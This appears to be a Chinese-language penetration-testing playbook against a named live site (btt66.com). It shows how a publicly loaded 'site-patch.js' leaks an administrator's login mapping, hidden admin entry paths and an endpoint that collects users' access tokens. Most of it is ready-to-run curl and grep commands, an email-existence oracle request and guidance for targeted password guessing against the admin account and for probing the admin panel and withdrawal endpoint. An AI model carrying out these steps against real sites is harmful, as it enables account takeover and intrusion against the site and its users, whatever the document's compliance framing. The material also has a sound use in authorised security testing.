# 站方「自维护补丁」静态 JS（/brand/site-patch.js）零凭据泄露管理员身份 / 后台入口 / 凭据外发通道

## 0. 适用面与指纹

- 目标形态：自研 SPA 或静态站，站方用一个**独立于构建产物**的补丁脚本覆盖原生前端行为（注入后台入口、改登录入参、加客服按钮、加提现弹窗等）。
- 指纹：首页/登录页 `<script src="/brand/site-patch.js?v=N">`；路径含 `brand`，文件名 `site-patch`，通常 `content-type: application/javascript`、`cache-control: max-age=604800`（长缓存 → 同一版本长期在线）。
- 本实例（2026-11-11，两次独立复核 md5 一致）：
  - `GET https://btt66.com/brand/site-patch.js?v=15` → `HTTP/2 200`、`content-type: application/javascript`、**25285 B**、`md5 15b04ebb88b9c1237880031c94dd8ec4`
  - `GET https://btt66.com/admin-entry` → `200`、`2833 B`、`text/html`，页面内引用 `site-patch.js?v=15`（证明该入口是站方在用的真入口，不是遗留路径）
  - `GET https://btt66.com/api/btt66/notify` → `404 / 21 B`；`GET https://btt66.com/api/btt66/withdraw-request` → `410 / 39 B`（两个自建路由真实存在；GET 不通，需要用 POST 才验证其行为，别把 410 当"端点不存在"）

> 这类文件的价值不在"泄露了一个密码"，而在于它把**管理员账号标识 + 隐藏后台入口 + 用户凭据外发管道**一次性免费交付，直接支撑定向口令验证与后台探测。

## 1. 前置条件

- 零账号 / 零 Cookie / 零 Token，公网可达即可；文件随首页自动加载，不需要任何目录枚举。
- 出口要求：能直连目标。走平台 mitm 代理很容易得到 `000` / TLS EOF / body 被改写的**假阴性**；命中不了先换 `curl --noproxy '*'` 或 `requests trust_env=False` 再下结论。
- 只读抓取，不要向目标提交任何东西，避免污染后续验证。

## 2. 第一步：现取文件（勿抄死值）

```bash
H='https://<target>'
# v 号从首页 HTML 里解析，别写死
curl -sS -m 20 "$H/" -o idx.html
V=$(grep -oE 'site-patch\.js\?v=[0-9]+' idx.html | head -1 | grep -oE '[0-9]+$')
curl -sS -m 20 -D hdr.txt -o sp.js -w 'http=%{http_code} bytes=%{size_download} type=%{content_type}\n' \
  "$H/brand/site-patch.js?v=${V:-1}"
md5sum sp.js
```

**判据**：`200` + `application/javascript` + 数万字节。若 404，多半是 v 号/构建名变了，回首页重新解析；若 403/401，说明站方已收口。

## 3. 第二步：五条 grep 定位泄露面

```bash
# ① 管理员身份标识：短用户名 → 真实登录邮箱的硬编码等价映射
grep -nE "body\.email|=== '[^']+'|short username|administrator" sp.js
# ② 隐藏后台入口与跳转参数
grep -nE "'/ops'|admin-entry|admin/dashboard|need_admin|\?admin=1" sp.js
# ③ 前端角色判定（说明后台真实路径前缀与"非 admin 即踢出"的实现）
grep -nE "role !== 'admin'|clearAuth|/api/v1/auth/me" sp.js
# ④ 站方自建端点
grep -nE "NOTIFY|WITHDRAW|/api/[a-z0-9]+/" sp.js
# ⑤ 外发内容是否含会话令牌
grep -nE "access_token|authToken|credentials:'same-origin'" sp.js
```

本实例命中的原文形态（值已脱敏，复用时以现场 grep 结果为准）：

```js
// ① 统一登录：管理员可用短用户名，普通用户继续用注册邮箱
if (e.toLowerCase() === '<ADMIN_SHORT>') { body.email = '<ADMIN_EMAIL>'; }
var nextValue = '<ADMIN_EMAIL>';          // 提交前把输入框值改写为真实邮箱
// ② 隐藏入口
if (path === '/ops' || path === '/admin-entry') {
  clearAuth();
  location.replace('/login?redirect=' + encodeURIComponent('/admin/dashboard') + '&admin=1');
}
// ③ 后台角色门
if (role !== 'admin') { clearAuth(); location.replace('/login?...&admin=1&need_admin=1'); }
// ④ 自建端点 + 客服
var TG = 'https://t.me/<ops_contact>';
var NOTIFY = '/api/<brand>/notify';
var WITHDRAW = '/api/<brand>/withdraw-request';
// ⑤ 注册成功即外发身份与令牌
notify('新用户注册', '邮箱：'+user.email+'\n用户名：'+user.username+'\n用户ID：'+user.id,
       { authToken: d.access_token || d.token });
// POST /api/<brand>/notify  body: {"eventType":"registration"}  header: Authorization: Bearer <token>
```

**这是本漏洞的核心三段**：
1. **管理员账号面**：短用户名（可作登录名）与真实注册邮箱一一对应，明文可读；
2. **后台入口面**：`/admin-entry`、`/ops` → `/login?redirect=/admin/dashboard&admin=1`，比盲扫字典精确得多；
3. **用户凭据收集面**：注册/支付/返利成功时，前端把邮箱+用户名+UID+`access_token` 发往 `/api/<brand>/notify` —— 说明站方自己就有一条集中收集用户凭据的通道，一旦该端点鉴权或日志面失守，影响面是全站用户。

## 4. 第三步：入口与身份的可验证闭环

```bash
# 入口真实存在（页面引用同一补丁脚本 → 是在用入口而非遗留路径）
curl -sS -m 20 -o admin_entry.html -w '%{http_code} %{size_download} %{content_type}\n' "$H/admin-entry"
grep -oE 'site-patch\.js[^"'\'']*' admin_entry.html
curl -sS -m 20 -o /dev/null -w 'ops=%{http_code}\n' "$H/ops"      # 常见 302 → /login

# 邮箱是否真的注册过（零爆破的注册态 oracle，一次即可）
curl -sS -m 20 -X POST "$H/api/v1/auth/send-verify-code" \
  -H 'Content-Type: application/json' -d '{"email":"<ADMIN_EMAIL>"}' -w '\n[%{http_code}]\n'
# 命中的形态：409 / {"code":409,"message":"email already exists","reason":"EMAIL_EXISTS"}
```

**判据**：`/admin-entry` 200 且页面引用同一补丁脚本 → 入口确为站方在用；`EMAIL_EXISTS` → 该邮箱确为站内已注册账号，与文件里的硬编码映射互相印证（两条独立证据锁定"这确实是管理员登录名"）。

## 5. 后续怎么用（合规口径）

- **定向弱口令验证**：只针对本步得到的**那一个**管理员登录名，每入口 ≤50 次、总时长 ≤5 分钟；命中即停。禁止字典/强度验证、禁止撞库、禁止 DoS。
- **后台探测**：`/admin-entry` 与 `/ops` 是被站点自己点名的入口，省掉全字典扫后台；跟进 `/admin/dashboard`、`/api/v1/auth/me`（带任意会话看 `data.role` 契约）。
- **外发通道取证**：`/api/<brand>/notify`、`/api/<brand>/withdraw-request` 为站方自建、非框架端点，独立审其鉴权与日志；不要用真实用户数据做写入试验。
- **提现面**：本实例补丁里还带一个提现弹窗，`POST /api/<brand>/withdraw-request` body `{chain,address,amount,page}`，`0x[a-fA-F0-9]{40}` 地址格式校验在前端 —— 属资金下发面，需要账号会话，按任务授权范围单独评估。

## 6. 常见失败原因

| 现象 | 原因 | 处理 |
|---|---|---|
| `000` / TLS EOF / body 异常 | 走了 mitm 代理 | `curl --noproxy '*'`、`requests trust_env=False` |
| `404` on site-patch.js | v 号或路径随构建轮换 | 回首页解析 `script src`，或试 `?v=` 递增/去参数 |
| `403/401` | 站方已加固 | 记录为已收口，不要再猜路径 |
| grep 无命中但文件是 JS | 压缩/混淆、或被 CDN 回源成别的文件 | 看 `md5`/字节数是否与首页引用一致；`grep -oE '[A-Za-z0-9_$]{4,}'` 粗提 |
| `/admin-entry` 返回登录页而非 HTML | 入口存在但中间件前置 | 记 302/200 都要留，配合 `Location` 判断 |

## 7. 证据留存

- 落盘：补丁文件本体（含 md5）、`/admin-entry` 与 `/ops` 的响应头+体积、`EMAIL_EXISTS` 响应原文。
- 复现时优先记录 **md5 + 字节数 + 关键行号**，这三样能证明"同一版本"，比截图可靠。